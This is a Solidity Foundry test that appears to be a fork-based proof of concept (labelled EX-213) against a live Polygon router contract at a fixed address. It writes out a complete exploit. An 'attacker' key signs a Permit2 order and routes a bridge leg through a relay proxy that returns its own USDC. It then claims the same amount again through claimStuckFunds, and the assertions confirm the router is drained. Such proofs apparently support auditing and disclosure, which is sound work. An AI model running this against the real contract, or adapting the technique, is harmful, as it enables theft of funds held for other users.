// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.35;

import {Test} from "forge-std/Test.sol";
import {console2} from "forge-std/console2.sol";

interface IERC20C {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
}

interface IFanOutC {
    struct BridgeLeg { address provider; uint16 splitBps; bytes bridgeCalldata; }
    struct Order {
        bytes32 intentId;
        bytes32 legsHash;
        bytes32 nativeFeesHash;
        uint256 deadline;
        address account;
        address refundRecipient;
        address integratorRecipient;
        uint16 integratorBps;
        uint256 signedFeeAmount;
        bytes32 extraHash;
    }
    function owner() external view returns (address);
    function paused() external view returns (bool);
    function relayerEnabled() external view returns (bool);
    function maxBatchLegs() external view returns (uint256);
    function hashLegs(BridgeLeg[] calldata) external pure returns (bytes32);
    function hashNativeFees(uint256[] calldata) external pure returns (bytes32);
    function bridgeAndCallBatch(BridgeLeg[] calldata legs, uint256[] calldata nativeFees, Order calldata order, uint256 permit2Nonce, bytes calldata signature, address tokenIn, uint256 totalAmountIn) external payable;
    function claimStuckFunds(bytes32 intentId, uint256 legIdx) external;
    function refundReserved(address) external view returns (uint256);
}

struct Call3Value { address target; bool allowFailure; uint256 value; bytes callData; }

/// @notice EX-213 live fork proof at fresh Polygon pin 99625185.
/// Run from broadcast/: forge test --match-path test/Ex213Fork.t.sol -vv
contract Ex213ForkTest is Test {
    address constant FANOUT = 0x925A2EdA850f786fc40BEF6AFb42c2B36631d391;
    address constant USDC = 0x3c499c542cEF5E3811e1192ce70d8cC03d5c3359;
    address constant PERMIT2 = 0x000000000022D473030F116dDEE9F6B43aC78BA3;
    address constant RELAY_PROXY = 0xCcC88a9d1B4ED6b0EABA998850414b24f1c315bE;

    function _signPermit2(uint256 pk, IFanOutC.Order memory o, uint256 nonce, uint256 amount) internal view returns (bytes memory) {
        bytes32 tokenPermissionsHash = keccak256(abi.encode(
            keccak256("TokenPermissions(address token,uint256 amount)"), USDC, amount
        ));
        bytes32 orderTypeHash = keccak256(
            "CherumOrder(bytes32 intentId,bytes32 legsHash,bytes32 nativeFeesHash,uint256 deadline,address account,address refundRecipient,address integratorRecipient,uint16 integratorBps,uint256 signedFeeAmount,bytes32 extraHash)"
        );
        bytes32 orderHash = keccak256(abi.encode(
            orderTypeHash, o.intentId, o.legsHash, o.nativeFeesHash, o.deadline, o.account,
            o.refundRecipient, o.integratorRecipient, o.integratorBps, o.signedFeeAmount, o.extraHash
        ));
        string memory witnessTypeString = "CherumOrder order)CherumOrder(bytes32 intentId,bytes32 legsHash,bytes32 nativeFeesHash,uint256 deadline,address account,address refundRecipient,address integratorRecipient,uint16 integratorBps,uint256 signedFeeAmount,bytes32 extraHash)TokenPermissions(address token,uint256 amount)";
        bytes32 typeHash = keccak256(abi.encodePacked(
            "PermitWitnessTransferFrom(TokenPermissions permitted,address spender,uint256 nonce,uint256 deadline,",
            witnessTypeString
        ));
        bytes32 structHash = keccak256(abi.encode(typeHash, tokenPermissionsHash, FANOUT, nonce, o.deadline, orderHash));
        bytes32 domainSep = keccak256(abi.encode(
            keccak256("EIP712Domain(string name,uint256 chainId,address verifyingContract)"),
            keccak256("Permit2"), block.chainid, PERMIT2
        ));
        bytes32 digest = keccak256(abi.encodePacked("\x19\x01", domainSep, structHash));
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        return abi.encodePacked(r, s, v);
    }

    function test_EX213_Polygon_claimStuckFunds() public {
        vm.createSelectFork("https://polygon.drpc.org", 99625185);
        assertEq(block.chainid, 137);
        uint256 pk = uint256(keccak256("ex213-fresh-fork-test-key"));
        address attacker = vm.addr(pk);
        console2.log("fork block", block.number);
        console2.log("attacker", attacker);
        uint256 stray = IERC20C(USDC).balanceOf(FANOUT);
        uint256 reservedBefore = IFanOutC(FANOUT).refundReserved(USDC);
        console2.log("stray USDC", stray);
        console2.log("refundReserved", reservedBefore);
        assertEq(stray, 30000);
        assertEq(reservedBefore, 106660048);
        assertEq(IFanOutC(FANOUT).paused(), false);
        assertEq(IFanOutC(FANOUT).maxBatchLegs(), 12);
        assertEq(IFanOutC(FANOUT).relayerEnabled(), false);

        deal(USDC, attacker, stray);
        vm.prank(attacker);
        IERC20C(USDC).approve(PERMIT2, type(uint256).max);

        address[] memory tokens = new address[](1); tokens[0] = USDC;
        uint256[] memory amounts = new uint256[](1); amounts[0] = stray;
        Call3Value[] memory calls = new Call3Value[](1);
        calls[0] = Call3Value({target: USDC, allowFailure: false, value: 0,
            callData: abi.encodeWithSignature("transfer(address,uint256)", attacker, stray)});
        bytes memory relayCalldata = abi.encodeWithSelector(bytes4(0xf9e4bab4), tokens, amounts, calls, attacker, address(0), bytes(""));
        IFanOutC.BridgeLeg[] memory legs = new IFanOutC.BridgeLeg[](1);
        legs[0] = IFanOutC.BridgeLeg({provider: RELAY_PROXY, splitBps: 10000, bridgeCalldata: relayCalldata});
        uint256[] memory nativeFees = new uint256[](1); nativeFees[0] = 0;
        uint256 deadline = block.timestamp + 3601;
        bytes32 intentId = keccak256("ex213-fork-intent");
        IFanOutC.Order memory order = IFanOutC.Order({
            intentId: intentId, legsHash: IFanOutC(FANOUT).hashLegs(legs), nativeFeesHash: IFanOutC(FANOUT).hashNativeFees(nativeFees),
            deadline: deadline, account: attacker, refundRecipient: attacker,
            integratorRecipient: address(0), integratorBps: 0, signedFeeAmount: 0, extraHash: bytes32(0)
        });
        bytes memory sig = _signPermit2(pk, order, 42, stray);
        vm.prank(attacker);
        uint256 g0 = gasleft();
        IFanOutC(FANOUT).bridgeAndCallBatch(legs, nativeFees, order, 42, sig, USDC, stray);
        uint256 gOpen = g0 - gasleft();
        console2.log("open callGas", gOpen);
        assertEq(IERC20C(USDC).balanceOf(attacker), stray, "own recovered");
        assertEq(IERC20C(USDC).balanceOf(FANOUT), stray, "stray untouched");
        vm.prank(attacker);
        (bool early,) = FANOUT.call(abi.encodeWithSignature("claimStuckFunds(bytes32,uint256)", intentId, 0));
        assertFalse(early, "claim before deadline must revert");
        vm.warp(deadline + 1);
        vm.prank(attacker);
        uint256 g1 = gasleft();
        IFanOutC(FANOUT).claimStuckFunds(intentId, 0);
        uint256 gClaim = g1 - gasleft();
        console2.log("claim callGas", gClaim);
        console2.log("attacker final USDC", IERC20C(USDC).balanceOf(attacker));
        assertEq(IERC20C(USDC).balanceOf(attacker), 2 * stray, "profit = stray");
        assertEq(IERC20C(USDC).balanceOf(FANOUT), 0, "router drained");
        assertEq(IFanOutC(FANOUT).refundReserved(USDC), reservedBefore, "reserve restored");
    }
}
